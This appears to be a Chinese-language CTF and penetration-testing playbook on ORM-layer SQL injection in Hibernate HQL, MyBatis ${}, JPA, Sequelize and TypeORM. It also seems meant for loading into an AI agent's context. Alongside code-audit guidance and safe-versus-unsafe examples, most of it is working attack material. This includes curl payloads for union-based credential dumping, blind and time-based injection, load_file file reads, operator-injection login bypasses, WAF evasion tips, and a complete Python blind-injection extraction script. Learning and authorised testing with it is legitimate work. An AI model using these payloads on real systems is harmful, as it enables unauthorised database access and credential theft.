---
title: ORM 注入与查询层拼接注入
categories: ["web"]
topics: ["ORM 注入", "HQL 注入", "MyBatis ${} 注入", "order by 注入"]
signals: ["hql", "jpql", "createQuery", "mybatis", "order by", "sequelize", "typeorm", "sqlalchemy"]
load_when: 遇到 SQL 报错但无直接字符串拼接、或确信 ORM 框架下仍存在注入面时加载
---

# ORM 注入与查询层拼接注入

> **适用版本**：Hibernate 5.x–6.x / Spring Data JPA、MyBatis 3.x、MyBatis-Plus 3.x、Sequelize 6.x、TypeORM 0.3.x、SQLAlchemy 1.4–2.x
> **最后更新**：2026-12-06
> **覆盖**：HQL/JPQL 拼接、MyBatis `${}` 与 order by、JPA EntityManager.createQuery、原生查询逃逸、ORM 转义盲区与二次拼接
> **参考**：Hibernate 官方用户指南、MyBatis 官方文档、Sequelize 文档、OWASP SQL Injection

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：SQL 语法报错信息里出现 HQL 风格的对象名（`com.demo.User`、`User.username`）而不是表名；或报错里出现 `org.hibernate.hql.internal.ast.QuerySyntaxException`；或 MyBatis 的 `BadSqlGrammarException` 但工程里搜不到手写 SQL 拼接。

**5 分钟命令清单**

```bash
# 1) 找出所有 ORM 查询入口（Java 生态）
grep -rn "createQuery\|createNativeQuery\|createSQLQuery" --include=*.java src/
grep -rn '\${' --include=*.xml src/main/resources/mapper/
grep -rn "@Query\|@Modifying" --include=*.java src/

# 2) Node 生态：找出原生查询与字符串拼接
grep -rn "sequelize.query\|createQueryBuilder\|queryRunner\|getRepository.*query(" --include=*.js --include=*.ts src/
grep -rn "\\\$\\{" --include=*.js --include=*.ts src/ | grep -i "select\|where\|order"

# 3) Python 生态
grep -rn "text(\|from_statement\|\.execute(f\"" --include=*.py .

# 4) 确认报错是否回显（关键判定）
curl -s "http://target/search?q=1'" | head -40
```

| 现象 | 推断 |
| --- | --- |
| 报错含 `QuerySyntaxException` / HQL 类名 | Hibernate HQL 拼接，走对象式注入 |
| 报错含 `BadSqlGrammarException` 且 XML 里有 `${}` | MyBatis 字符串替换，走 SQL 注入 |
| 参数放 `#{}` 但 order by/表名位置可控 | 预编译不覆盖标识符，仍是注入点 |
| 报错含 `ER_PARSE_ERROR` + `Sequelize` 栈 | Sequelize 原生查询逃逸 |
| 输入被单引号包裹但 `%` 未转义 | 存在二次拼接或 LIKE 语义注入 |
| 报错为空但结果集随输入长度变化 | 布尔/时间盲注，先建基线再测延迟 |

## 核心知识点

### HQL / JPQL 字符串拼接注入

Hibernate 的 HQL 不是 SQL，注入后能操纵的是**实体与属性**，不是表与列。拼接示例：

```java
String hql = "from User u where u.name = '" + name + "'";
Query q = session.createQuery(hql);
```

注入 `' or u.password like 'a%` 可做布尔探测；注入 `' or 1=1 --` 在 HQL 中**不一定成立**（HQL 的 `--` 注释支持依版本而定，多数场景用 `/* */` 或直接把剩余引号吃掉）。HQL 允许子查询与函数调用，因此常见利用是：

- 布尔盲注：`' and substring(u.password,1,1)='a`
- 报错注入：通过 `cast(... as ...)` 制造类型错误回显
- 跨实体读取：HQL 支持 `from User u, Secret s where ...` 的笛卡尔积形式
- **HQL 无法直接 `union select`**，需要靠子查询或实体关联；这是很多人卡住的地方

Hibernate 6 起 HQL 解析更严格，函数名与关键字大小写、注释语法有变化，payload 需按版本调整（**需实测**）。

### MyBatis 的 `${}` 与 `#{}` 本质差异

`#{}` 走 `PreparedStatement` 占位符，参数值不会被解析为 SQL；`${}` 是**文本替换**，在 SQL 发送前就完成了字符串拼接。因此：

```xml
<select id="find" resultType="User">
  select * from user where name = #{name} order by ${sort}
</select>
```

`name` 安全，`sort` 完全可控。order by 位置的注入不能 `union`，因为语法位置不允许，典型利用是：

- 布尔盲注：`(case when (select substr(password,1,1) from user limit 1)='a' then id else name end)`
- 时间盲注：`(select 1 from (select sleep(3))a)`
- 堆叠/多语句：取决于 JDBC `allowMultiQueries`（MySQL 默认 false）

`${}` 出现在 `like` 时：`like '%${q}%'` 可注入 `%' or 1=1 -- `。

### JPA EntityManager 与 Spring Data 的三条危险路径

1. `em.createQuery("... " + input)`：HQL 拼接，同上。
2. `em.createNativeQuery("... " + input)`：直接原生 SQL，回到经典注入，可 `union`。
3. Spring Data 派生查询本身安全，但 `@Query(nativeQuery = true)` 中写 `?1` 安全，写 `:param` 拼进 `order by`/表名不安全；`Sort` 对象若由用户字符串 `Sort.by(userInput)` 构造，会拼到 SQL 尾部，历史上存在属性白名单缺失导致的注入（**需实测版本**）。

`JpaSort.unsafe(...)` 是显式不安全 API，出现即为高危信号。

### Sequelize / TypeORM 原生查询逃逸

Sequelize 的 `where` 对象默认参数化，但以下会逃逸：

```js
sequelize.query(`select * from u where name = '${name}'`);       // 纯拼接
sequelize.query('select * from u where name = :n', {replacements:{n:name}}); // 安全
sequelize.query('select * from u where name = ?', {replacements:[name]});    // 安全
```

`replacements` 是参数化，`sequelize.escape` 是手动转义（易漏）。另有一类**操作符注入**：把用户 JSON 直接喂给 `where`，`{"$gt": ""}` 之类旧版操作符可绕过认证判断（Sequelize 5 起默认关闭 `$` 操作符别名，**需实测**）。

TypeORM 侧：

```ts
repo.query(`select * from u where name = '${name}'`);        // 拼接
repo.createQueryBuilder('u').where(`u.name = '${name}'`);     // 拼接
repo.createQueryBuilder('u').where('u.name = :n', {n:name});  // 安全
```

`orderBy(userInput)` 与 `addOrderBy` 的字段名不做参数化，`orderBy("(case when ... end)")` 可用。

### ORM 转义盲区与二次拼接

ORM 的安全边界只在**值**，不在**标识符**（表名、列名、order by、`limit` 后的表达式的一部分）。因此任何"让用户选排序字段/选表"的功能天生是注入面。二次拼接的典型场景：

- ORM 查出字符串后再拼进另一条原生 SQL（日志、报表、导出模块）
- 分页插件把 `orderBy` 原样拼回 SQL
- 动态数据源/多租户把租户名拼进 `from` 子句
- GraphQL/JOIN 参数被展开为字段列表

判定方法：在代码里搜"ORM 查询返回值 → 字符串拼接 → 又一次 execute/query"的链条，这类点往往没有参数化保护。

### 报错信息与日志的价值

ORM 的异常栈经常把**完整 SQL/HQL** 打出来（Hibernate 的 `show_sql`、MyBatis 的 `StdOutImpl`、Sequelize 的 `logging: console.log`）。CTF 里优先触发一个语法错误拿到完整语句模板，再照模板构造 payload，比盲猜快得多。

## 攻击链与解题流程

### Step 1
**目的**：确认注入点属于"值注入"还是"标识符注入"。
**命令**：
```bash
curl -s "http://t/?sort=id" ; curl -s "http://t/?sort=id,1"
curl -s "http://t/?sort=(select%201)"
```
**前提**：有可控的排序/字段/表名参数。
**失败分支**：若 `(select 1)` 报语法错而 `id,1` 正常，说明是 order by 注入且不支持子查询写法，改 `case when` 形式。

### Step 2
**目的**：拿到完整语句模板。
**命令**：
```bash
curl -s "http://t/?q='" -o err.html && grep -o "select .*from .*" err.html
```
**前提**：报错回显或日志可读。
**失败分支**：无回显时改盲注，直接进入 Step 3。

### Step 3
**目的**：建布尔基线。
**命令**：
```bash
curl -s "http://t/?q=1' and '1'='1" | wc -c
curl -s "http://t/?q=1' and '1'='2" | wc -c
```
**前提**：页面长度或内容随条件变化。
**失败分支**：两次长度相同 → 试时间盲注（`sleep`）或 HQL 专用函数。

### Step 4
**目的**：按 ORM 类型选择提取通道。
**命令**：
```bash
# 原生 SQL：union
curl -s "http://t/?q=1' union select 1,username,password from user-- -"
# HQL：子查询拼字符串
curl -s "http://t/?q=x' or (select substring(u.password,1,1) from User u)='a"
# order by：case when
curl -s "http://t/?sort=(case when (select 1)=1 then id else name end)"
```
**前提**：Step 1 已确认语法族。
**失败分支**：HQL 报"unexpected token" → 去掉 `--`，改用 `/*` 或参数位数对齐。

### Step 5
**目的**：升级为文件/命令执行（仅在允许范围内）。
**命令**：
```bash
# MySQL 原生查询路径
curl -s "http://t/?q=1' union select 1,load_file('/flag'),3-- -"
```
**前提**：数据库账号有 `FILE` 权限且为原生 SQL 注入。
**失败分支**：`secure_file_priv` 限制 → 改读数据库内表或用 `information_schema` 枚举。

## 常见变体与绕过

- **HQL 关键字过滤**：过滤 `or`/`and` 时用大小写混写、`||`、`or/**/`；Hibernate 对空白敏感度较低。
- **`${}` 被 WAF 拦**：改在 `like` 里用 `%` 通配做前缀爆破，无需引号。
- **order by 白名单**：若前端有枚举，试大小写、加后缀（`id desc`）、逗号多列绕过朴素白名单。
- **预编译假象**：`#{}` 里传的是"看起来像 SQL"的字符串仍安全；真正的风险在 `${}`、`Sort.by`、`orderBy`、`createNativeQuery`。
- **JPA `Sort` 注入**：`Sort.by(PageRequest.of(..., Sort.by(userSort)))`，`userSort` 若含 `,` 或括号可能改变语句。
- **Sequelize 操作符注入**：`{"$ne": null}`、`{"$regex": "^a"}` 绕过 `findOne({where:{password:input}})`。
- **TypeORM `where` 拼接 vs 参数**：同一方法名，两种写法安全性完全相反，必须看源码。
- **二次注入**：注册时写入的恶意用户名，在后台报表拼接时触发。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| sqlmap | 1.7+ | 原生 SQL 注入自动化（需 `--dbms` 明确） |
| Burp Suite | 2023+ | 手工布尔/时间盲注 |
| python3 | 3.10+ | 自定义盲注脚本 |
| requests | 2.31+ | HTTP 交互 |
| jq | 1.6+ | 处理 JSON 接口 |

### 模板一：通用布尔盲注脚本

```python
#!/usr/bin/env python3
"""布尔盲注：适用于值注入与 order by 注入。"""
import sys, requests

URL, PARAM = "http://target/search", "q"
TRUE_MARK = "admin"   # 为真时页面必然出现的字符串

def oracle(payload: str) -> bool:
    r = requests.get(URL, params={PARAM: payload}, timeout=10)
    return TRUE_MARK in r.text

def extract(expr: str, maxlen: int = 64) -> str:
    out = ""
    for i in range(1, maxlen + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            # 原生 SQL 写法：(select ord(substr((expr),i,1)))>mid
            p = f"1' and (select ord(substr(({expr}),{i},1)))>{mid}-- -"
            if oracle(p):
                lo = mid + 1
            else:
                hi = mid
        if lo <= 32:
            break
        out += chr(lo)
        print(f"\r{out}", end="", file=sys.stderr)
    return out

if __name__ == "__main__":
    print(extract("select password from user limit 1"))
```

### 模板二：order by 注入探测

```bash
# 1) 确认可控
for p in "id" "id,1" "(select 1)" "(case when 1=1 then id else name end)"; do
  echo "== $p"; curl -s -G --data-urlencode "sort=$p" "http://target/list" | wc -c
done
# 2) MySQL 时间盲注
curl -s -G --data-urlencode "sort=(select 1 from (select sleep(3))a)" "http://target/list" -w '%{time_total}\n'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 HQL 当 SQL 打 | `union select` 报语法错 | 先看报错里是否有实体类名，改用子查询 |
| 认为 `#{}` 全能防 | order by 仍可注入 | 在 XML 里搜 `${}` 与 `<if>` 动态拼接 |
| HQL 注释用 `--` | payload 后半段报错 | 换 `/* */` 或补引号平衡 |
| 忽略 `${}` 在 like 中 | 单引号被转义但通配符生效 | 测 `%`、`_` 是否改变结果集 |
| Sequelize 误判 | `where` 对象看似安全 | 检查是否有 `$` 操作符注入、是否用 `sequelize.query` 拼接 |
| 盲注基线不稳 | 真/假长度偶发相同 | 取 3 次样本，用内容指纹代替长度 |
| 二次拼接漏查 | 前台无注入点 | 搜"查询结果再拼接执行"的代码链 |

## 进阶方向

- 研究 Hibernate 6 的 HQL 解析器变更对 payload 的影响（函数名、注释、`in` 表达式）。
- MyBatis-Plus 的 `QueryWrapper.apply()`、`last()` 是常见注入放大点，值得单独建字典。
- 关注 `Sort.unsafe`、`JpaSort.unsafe` 在现代 Spring 项目中的实际使用率，评估真实攻击面。
- 研究多租户动态表名场景（`from ${tenant}_order`）的注入可行性与 WAF 绕过。
- 探索 ORM 层注入在 GraphQL（`orderBy` 枚举被展开为字符串）中的新形态。

## 参考来源

1. Hibernate ORM User Guide — https://docs.jboss.org/hibernate/orm/6.4/userguide/html_single/Hibernate_User_Guide.html （访问于 2026-12-06）
2. MyBatis Dynamic SQL 与 `${}` 说明 — https://mybatis.org/mybatis-3/sqlmap-xml.html （访问于 2026-12-06）
3. Sequelize v6 Querying Guide — https://sequelize.org/docs/v6/core-concepts/model-querying-basics/ （访问于 2026-12-06）
4. TypeORM QueryBuilder 文档 — https://typeorm.io/select-query-builder （访问于 2026-12-06）
5. OWASP SQL Injection Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html （访问于 2026-12-06）
6. OWASP WSTG: Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection （访问于 2026-12-06）
7. PortSwigger SQL Injection Labs — https://portswigger.net/web-security/sql-injection （访问于 2026-12-06）
8. sqlmap 官方文档 — https://github.com/sqlmapproject/sqlmap/wiki/Usage （访问于 2026-12-06）
